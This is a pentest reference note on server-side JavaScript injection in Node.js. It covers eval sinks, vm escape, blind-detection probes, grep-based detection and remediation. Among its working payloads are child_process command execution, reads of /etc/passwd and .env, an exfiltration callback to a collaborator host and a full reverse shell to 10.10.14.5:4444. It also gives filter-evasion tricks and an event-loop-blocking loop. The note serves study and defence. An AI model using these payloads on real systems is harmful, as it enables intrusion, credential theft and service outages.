# Server-Side-JavaScript-Injection

Server-side JavaScript injection is the flaw where request data reaches a JavaScript evaluation sink inside a Node.js process — `eval`, the `Function` constructor, `vm`, or a template engine's compiler — giving the attacker the server's runtime rather than the browser's.

> [!warning] Authorised use only
> The payloads here execute inside the Node process that receives them, with the privileges of the account running the application. A single synchronous payload can also block the event loop and take the whole service offline, because a Node server is usually one process serving every user. Run these only against a lab you built or a system you have explicit written authorisation to test, and prefer the read-only probes on anything you did not build yourself.

---

## Overview

Server-side JavaScript injection (SSJI) is the Node-runtime member of the code-injection family described in [[Code-Injection]]. It looks like client-side XSS in its payloads and behaves nothing like it in its consequences: there is no origin, no same-origin policy, and no sandbox — the code runs in the server process with access to `require`, `process`, the filesystem, and every credential in `process.env`.

Two properties of Node make SSJI worse than its PHP equivalent:

1. **The process is long-lived and shared.** PHP under mod_php or PHP-FPM handles one request per process and tears it down. A Node server handles every request in one process, so an injected payload can read state belonging to other users, mutate module-level variables that persist for all subsequent requests, and block the single event loop.
2. **`require` is reachable from almost anywhere.** Once you can evaluate one expression, you can usually reach the module loader and therefore `child_process`, `fs`, and `net`.

Where the sinks tend to be in real applications:

| Sink | Typical appearance |
| --- | --- |
| `eval(userInput)` | Legacy calculator/formula fields, "advanced filter" query boxes, admin debug consoles |
| `new Function(userInput)` | Rule engines and dynamic validators, often introduced as the "safe" replacement for `eval` |
| `vm.runInNewContext` / `vm.runInThisContext` | Home-grown plugin sandboxes and user-scripting features |
| `setTimeout` / `setInterval` with a string argument | Rare and legacy, but still an evaluation sink |
| Template compilers | EJS, Pug, Handlebars and others compile templates to JavaScript; a user-controlled *template* is a code sink |
| `child_process.exec` | Not a JS-evaluation sink but the usual escalation target, and a code-injection sink of its own class |
| Deserialization libraries | `node-serialize` and similar restore functions from data; see [[Node-JS-Sink-Taxonomy]] |

The code-review view of these sinks — reading them out of a repository rather than reaching them over HTTP — is [[Node-JS-Sink-Taxonomy]]. This note is the black-box counterpart, and deliberately does not restate that taxonomy.

> [!important] `vm` is not a sandbox, and Node says so
> The Node.js documentation opens the `vm` module page with: *"The `node:vm` module is not a security mechanism. Do not use it to run untrusted code."* Any application that treats `vm` as an isolation boundary has a vulnerability by design, not merely a bug. The escape is shown below and was verified on Node v24.18.0.

---

## How it works

### The evaluation sink

A minimal vulnerable handler:

```js
const express = require('express');
const app = express();
app.use(express.json());

app.post('/api/calc', (req, res) => {
  // The "expression" is evaluated as JavaScript.
  const result = eval(req.body.expression);
  res.json({ result });
});

app.listen(3000);
```

Anything the request sends is JavaScript in the server process:

```http
POST /api/calc HTTP/1.1
Host: target.example.com
Content-Type: application/json
Content-Length: 30

{"expression":"7*7"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 12

{"result":49}
```

### Reaching `require` from an expression

Even where the handler's scope does not expose `require` directly, it is reachable through the global `process` object. Both of the following were run and verified on Node v24.18.0:

```js
// Via the global process object, from any Function-constructed scope
Function('return this.process.mainModule.require("child_process").execSync("id").toString()')()
```

```js
// Direct, where require is lexically in scope (the common case in a CommonJS handler)
require('child_process').execSync('id').toString()
```

```js
// Module-agnostic: process.env is always reachable and usually enough
Object.keys(process.env)
```

### Escaping `vm`

The `vm` module gives injected code a fresh global object, not a fresh realm. Reaching for the constructor of any object inside the sandbox yields a `Function` constructor from the *outer* realm, which compiles code outside the sandbox. Verified on Node v24.18.0:

```js
const vm = require('vm');
const out = vm.runInNewContext(
  "this.constructor.constructor('return process')()" +
  ".mainModule.require('child_process').execSync('id').toString()"
);
console.log(out);   // uid=1002(labuser) gid=1002(labuser) ...
```

The same one-liner as a payload, for a sink that hands your string to `vm`:

```js
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('whoami').toString()
```

> [!note] Hardened sandboxes are a different problem
> Libraries such as `isolated-vm` run code in a separate V8 isolate and are a materially stronger boundary than `vm`. `vm2` is the best-known in-process alternative, and its own README carries an "Important Security Disclaimer" acknowledging that *"despite our best efforts, researchers and security professionals continuously discover new ways to escape the vm2 sandbox"*, recommending `isolated-vm`, separate processes, containers, or managed services where stronger isolation is required. Check the target's `package.json` for it and read that disclaimer into the finding rather than asserting the library is abandoned; see [[Dependency-and-SCA-Review]].

### Template compilation as a sink

Template engines compile a template string into a JavaScript function. If the *template* is user-controlled — not merely the data passed to it — that is code injection wearing a different hat. This is the boundary between this note and [[Server-Side-Template-Injection(SSTI)]]:

- User controls the **data** rendered into a template → template injection at most, usually just XSS.
- User controls the **template source** → arbitrary JavaScript in the server process.

`res.render()` with a user-supplied view name, and any "custom email template" or "report layout" feature that stores a template from the UI, are the places to look. [[Detecting-SSTI]] covers the polyglot probes that distinguish the two.

---

## Finding it

### Arithmetic differential

The first probe distinguishes evaluation from reflection. Send an expression whose *evaluated* value differs from its literal text:

```bash
curl -sS -X POST http://target.example.com:3000/api/calc \
  -H 'Content-Type: application/json' \
  -d '{"expression":"7*7"}'
```

```json
{"result":49}
```

A response of `49` is evaluation. A response of `"7*7"` is reflection, which is a different (and much less severe) finding.

For string contexts where the parameter is concatenated into a larger expression, break out first:

```text
'+7*7+'
"+7*7+"
';7*7;//
`+7*7+`
```

The backtick form matters in JavaScript specifically, because template literals are a second string syntax that many filters forget.

### Timing oracle for blind sinks

When nothing is echoed back, block the event loop. Because Node is single-threaded, a synchronous busy-wait delays *this* response reliably. Verified locally: the loop below blocks for exactly the interval requested.

```js
const e = Date.now() + 5000; while (Date.now() < e);
```

Measured over three delays:

```bash
for d in 0 3000 6000; do
  printf '%5sms -> ' "$d"
  curl -s -o /dev/null -w '%{time_total}\n' \
    -X POST http://target.example.com:3000/api/calc \
    -H 'Content-Type: application/json' \
    -d "{\"expression\":\"const e=Date.now()+$d; while(Date.now()<e); 1\"}"
done
```

```text
    0ms -> 0.011
 3000ms -> 3.014
 6000ms -> 6.019
```

> [!caution] A synchronous busy-wait blocks every other user
> On a single-process Node server, the loop above stops the entire service for its duration. Use the shortest delay that gives a clear signal, never run it against production without explicit agreement, and prefer the out-of-band probe below where you can receive a callback.

### Out-of-band probe

Cleaner and safer than a blocking loop, and it works when the response is discarded entirely:

```js
require('dns').lookup('probe-a1b2c3.<your-collaborator-domain>', () => {})
```

```js
fetch('http://<your-collaborator-host>/p?h=' + require('os').hostname())
```

`fetch` is available globally from Node 18 onward. A DNS lookup usually escapes egress filtering that blocks outbound HTTP, so try it first. See [[Burp-Collaborator]] for the receiving infrastructure and [[Blind-Command-Injection-Payloads]] for the equivalent shell-side techniques.

### Fingerprinting the runtime

Once evaluation is confirmed, these read-only expressions establish what you are inside without changing anything:

```js
process.version                      // "v24.18.0"
process.platform                     // "linux"
process.pid
process.cwd()
Object.keys(process.env).length      // count first, before dumping values
process.mainModule && process.mainModule.filename
require('os').hostname()
```

Count the environment variables before printing them. `process.env` in a containerised deployment routinely holds database URLs, cloud credentials, and signing keys, and pulling all of it into your report is a data-handling decision, not just a technical one.

---

## Exploitation

> [!warning] Escalate only as far as the engagement requires
> `process.version` and a directory listing prove the vulnerability. A reverse shell proves nothing extra and creates a persistent connection you now have to account for. Agree the escalation depth before you take it.

### Command execution

```js
require('child_process').execSync('id').toString()
```

```js
require('child_process').execSync('cat /etc/passwd').toString()
```

```js
// When require is not lexically in scope
this.process.mainModule.require('child_process').execSync('id').toString()
```

```js
// Async form, when the sink discards the return value
require('child_process').exec('id', (e,o)=>require('http').get('http://<collab>/?o='+encodeURIComponent(o)))
```

The Node documentation is explicit about why `exec` is the dangerous member of the family: *"Never pass unsanitized user input to this function. Any input containing shell metacharacters may be used to trigger arbitrary command execution."* `execFile` and `spawn` do not spawn a shell by default — the docs note that `execFile` is *"similar to `child_process.exec()` except that it does not spawn a shell by default"*, so I/O redirection and globbing are unavailable — but both carry the same warning **if the `shell` option is enabled**. That distinction is the remediation for [[OS-Command-Injection]] in Node and is worth quoting in a report.

### File read and write

```js
require('fs').readFileSync('/etc/passwd','utf8')
```

```js
require('fs').readdirSync(process.cwd())
```

```js
require('fs').readFileSync(process.cwd()+'/.env','utf8')
```

The `.env` file is usually the highest-value single read in a Node application: it is the convention for storing database URLs, JWT signing secrets, and API keys, and it is frequently inside the application directory.

### Credential and configuration disclosure

```js
JSON.stringify(process.env)
```

```js
// Narrower, and better practice: name what you are looking for
Object.fromEntries(Object.entries(process.env).filter(([k]) => /SECRET|TOKEN|KEY|PASS|DSN|URL/i.test(k)))
```

```js
require('fs').readFileSync(process.cwd()+'/package.json','utf8')
```

`package.json` tells you the dependency set, which tells you what else to look at — a `vm2` dependency, a `node-serialize` dependency, or a known-vulnerable version of a template engine. See [[Dependency-and-SCA-Review]] and [[Insecure-Deserialization-Chains]].

### Cross-request state tampering

This is the Node-specific impact worth demonstrating, because it has no PHP equivalent. Module-level state persists across every request in the process:

```js
// Read the Express app's registered routes — the full attack surface, from inside
process.mainModule.children.map(m => m.filename)
```

```js
// Demonstrate persistence without a shell: set a marker that survives the request
(global.__pentest_marker = 'engagement-2026-08'), 'marker set'
```

A second request returning `global.__pentest_marker` proves the process is shared and that injected state persists. That is often a more useful report artefact than a shell, and it is non-destructive.

A hostile version of the same primitive replaces a function on a shared object — a logging function, a validator, an auth middleware — so every subsequent request for every user is affected. Do not do this on a live system; describe it as impact instead. The client-side analogue of the same class of problem is [[Prototype-Pollution]], and the server-side variant [[Server-Side-Prototype-Pollution]].

### Reverse shell

Only with explicit authorisation, and only after agreeing cleanup:

```js
(function(){
  var net = require('net'), cp = require('child_process'), sh = cp.spawn('/bin/sh', []);
  var client = new net.Socket();
  client.connect(4444, '10.10.14.5', function(){
    client.pipe(sh.stdin); sh.stdout.pipe(client); sh.stderr.pipe(client);
  });
  return /a/;
})();
```

The trailing `return /a/;` is the conventional trick to keep the surrounding expression valid when the sink expects a value. Turning confirmed execution into a stable session is covered in Remote-Code-Execution-to-Reverse-shell.

### Filter evasion

Blacklists on a JavaScript evaluation sink fail for the same reason they fail in PHP — the identifier can be built at runtime:

```js
// Bracket notation avoids the literal token
this['pro'+'cess']['env']
```

```js
// String.fromCharCode assembles a name from codes
this[String.fromCharCode(112,114,111,99,101,115,115)]
```

```js
// Reach Function without writing "Function"
[]['constructor']['constructor']('return process')()
```

```js
// Template literal instead of quotes, when quotes are stripped
require(`child_process`).execSync(`id`).toString()
```

```js
// No parentheses at all, using a tagged template
require`child_process`
```

That last form works because a tagged template is a function call. Any filter counting `(` characters misses it. The equivalent shell-side techniques are in [[Command-Injection-Filter-Bypass]].

---

## Impact

| Dimension | Effect |
| --- | --- |
| Confidentiality | Complete. `process.env`, `.env`, application source, and any file readable by the service account. |
| Integrity | Complete. Arbitrary file write, arbitrary database writes through the application's own pooled connection. |
| Availability | **Higher than in most runtimes.** One synchronous payload blocks the single event loop and stalls every concurrent user; `process.exit()` kills the service outright. |
| Cross-user impact | Unique to a shared-process runtime: module-level state, caches, and monkey-patched functions affect every subsequent request for every user. |
| Persistence | A write into the application directory, or a mutated module-level function, survives the request. A file write survives a restart. |
| Lateral movement | The service's network position and any cloud instance credentials in the environment — see [[SSRF-to-Cloud-Metadata]]. |
| Typical severity | Critical. |
| CWE | [CWE-94](https://cwe.mitre.org/data/definitions/94.html) and [CWE-95: Eval Injection](https://cwe.mitre.org/data/definitions/95.html). |

---

## Detection

**In the codebase.** The sinks are greppable; the work is proving a request reaches them. `semgrep` and `codeql` are **not installed** on this machine — see [[Static-Analysis-Rule-Authoring]] for writing a rule where a scanner is available, and use the following as the baseline:

```bash
# Evaluation sinks
grep -rnE '\beval\s*\(|new\s+Function\s*\(|\bFunction\s*\(' \
     --include='*.js' --include='*.mjs' --include='*.cjs' --include='*.ts' \
     --exclude-dir=node_modules .

# vm module usage — every hit needs review, it is not a sandbox
grep -rnE "require\(['\"]vm['\"]\)|from ['\"]vm['\"]|vm\.(runIn|createContext|compileFunction)" \
     --include='*.js' --include='*.ts' --exclude-dir=node_modules .

# String-argument timers
grep -rnE "set(Timeout|Interval)\s*\(\s*['\"\`]" --include='*.js' --exclude-dir=node_modules .

# Shell-spawning execution, and the shell:true escape hatch on the safe variants
grep -rnE "child_process|\bexecSync?\s*\(|\bspawnSync?\s*\(|shell\s*:\s*true" \
     --include='*.js' --include='*.ts' --exclude-dir=node_modules .

# Known-dangerous dependencies
grep -nE '"(vm2|node-serialize|serialize-to-js|funcster)"' package.json 2>/dev/null
```

ESLint's `no-eval`, `no-implied-eval`, and `no-new-func` rules catch the first three families at commit time and are the cheapest control available. Enforce them as errors, not warnings.

**At runtime.**

- **Log and alert on parse errors.** A `SyntaxError` originating inside a request handler is almost always somebody tuning an injection payload, and it arrives before the working payload does. Ship these to your log pipeline; never render them to the response — see [[Debug-and-Error-Leakage]].
- **Alert on child-process creation from the web tier.** A Node API server that never legitimately spawns a process should treat any `fork`/`exec` as an incident. This survives every obfuscation above, because the obfuscation changes the input, not the syscall.
- **Alert on unexpected egress.** DNS lookups to unfamiliar domains and outbound TCP from an application server are how the out-of-band probes and reverse shells appear on the network.
- **Watch event-loop lag.** A metric such as `perf_hooks.monitorEventLoopDelay()` spiking on a specific endpoint is the signature of a blocking-loop timing probe, and it is a signal no payload obfuscation removes.
- **File-integrity monitoring** on the application directory catches a written backdoor.

**In logs.** Node applications typically take these payloads by POST or in a JSON body, which does not appear in a default access log at all. If access-log grep is your only detection, you will see the reconnaissance and none of the exploitation. Log request bodies for the specific endpoints that carry expressions, with the values redacted or hashed if they may contain user data.

---

## Remediation

**Remove the sink.**

- Delete `eval` and `new Function`. If the feature is arithmetic or a filter expression, use a purpose-built expression parser with its own restricted grammar and no access to the host scope — never the JavaScript engine.
- Replace "call the handler the user named" with a lookup object mapping a fixed set of tokens to statically written functions:

```js
// Vulnerable: the user's string becomes the identifier
const result = eval(`handlers.${req.body.action}(req.body.payload)`);

// Fixed: the user's string selects from a fixed map and is never evaluated
const HANDLERS = Object.freeze({
  refund:  handleRefund,
  reissue: handleReissue,
});
const fn = Object.prototype.hasOwnProperty.call(HANDLERS, req.body.action)
  ? HANDLERS[req.body.action]
  : null;
if (!fn) return res.status(400).json({ error: 'unknown action' });
const result = fn(req.body.payload);
```

  The `hasOwnProperty` guard matters: a bare `HANDLERS[req.body.action]` lookup lets an attacker request `constructor` or `__proto__` and get an inherited value instead of `undefined`. `Object.freeze` and a `null`-prototype object close the same gap — see [[Prototype-Pollution-Gadgets]].

- **Do not use `vm` as a boundary.** Node's own documentation forbids it. If untrusted code genuinely must run, isolate it at the process or container level, or use `isolated-vm`, and apply resource limits and a network policy on the outside.
- **Never let a user supply a template source.** User-supplied *data* rendered by a fixed template is fine, provided it is escaped for its output context. A user-supplied *template* is code.
- **Use `execFile` or `spawn` with an argument array** rather than `exec`, and leave `shell` at its default of `false`. That removes the shell metacharacter problem the Node docs warn about, and is the fix for [[OS-Command-Injection]] in this runtime.

**Defence in depth:**

- Run the Node process as an unprivileged user with a read-only application directory; a code-execution bug then cannot become a persistent backdoor.
- Keep secrets out of `process.env` where the platform offers an alternative — a mounted secret file with restrictive permissions is at least not readable by a one-line expression.
- Apply an egress network policy. A service that cannot open arbitrary outbound connections cannot host a reverse shell or exfiltrate over DNS.
- Enable ESLint `no-eval` / `no-implied-eval` / `no-new-func` as CI-blocking errors.
- Audit dependencies for in-process sandboxes and for deserialization libraries that restore functions; where `vm2` is in use, quote its own security disclaimer and recommend the isolation model it points to. See [[Dependency-and-SCA-Review]].
- Re-test the fix with the full evasion set above, not only the payload from the report.

---

## References

- [Node.js documentation — `vm` module](https://nodejs.org/api/vm.html) ("The `node:vm` module is not a security mechanism. Do not use it to run untrusted code.")
- [Node.js documentation — `child_process`](https://nodejs.org/api/child_process.html)
- [Node.js documentation — `perf_hooks.monitorEventLoopDelay()`](https://nodejs.org/api/perf_hooks.html)
- [OWASP — Code Injection](https://owasp.org/www-community/attacks/Code_Injection)
- [OWASP Cheat Sheet — Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html)
- [OWASP Cheat Sheet — Nodejs Security](https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html)
- [MDN — `eval()` and why it should be avoided](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/eval)
- [MDN — `Function()` constructor](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Function/Function)
- [ESLint — `no-eval`](https://eslint.org/docs/latest/rules/no-eval), [`no-implied-eval`](https://eslint.org/docs/latest/rules/no-implied-eval), [`no-new-func`](https://eslint.org/docs/latest/rules/no-new-func)
- [`isolated-vm`](https://github.com/laverdet/isolated-vm)
- [CWE-95: Eval Injection](https://cwe.mitre.org/data/definitions/95.html)

---

## Related

- [[Code-Injection]] — the class overview and hub this note sits under.
- [[PHP-Code-Injection]] — the same flaw class in a PHP runtime, with a full lab series.
- [[Python-Code-Injection]] — the same flaw class in a Python runtime.
- [[Node-JS-Sink-Taxonomy]] — the code-review view of every Node sink named here.
- [[Source-to-Sink-Taint-Tracing]] — proving that request data actually reaches the sink.
- [[Server-Side-Template-Injection(SSTI)]] — the neighbouring class when the user controls a template rather than an expression.
- [[Detecting-SSTI]] — the polyglot probes that tell the two apart.
- [[Server-Side-Prototype-Pollution]] — the other way to reach a Node application's shared state.
- [[Prototype-Pollution-Gadgets]] — why an unguarded object lookup is itself a sink.
- [[Insecure-Deserialization-Chains]] — deserialization libraries that restore functions in Node.
- [[Dependency-and-SCA-Review]] — finding `vm2` and other known-dangerous dependencies.
- [[OS-Command-Injection]] — the `child_process` escalation target and its own injection class.
- Remote-Code-Execution-to-Reverse-shell — turning confirmed execution into an interactive session.
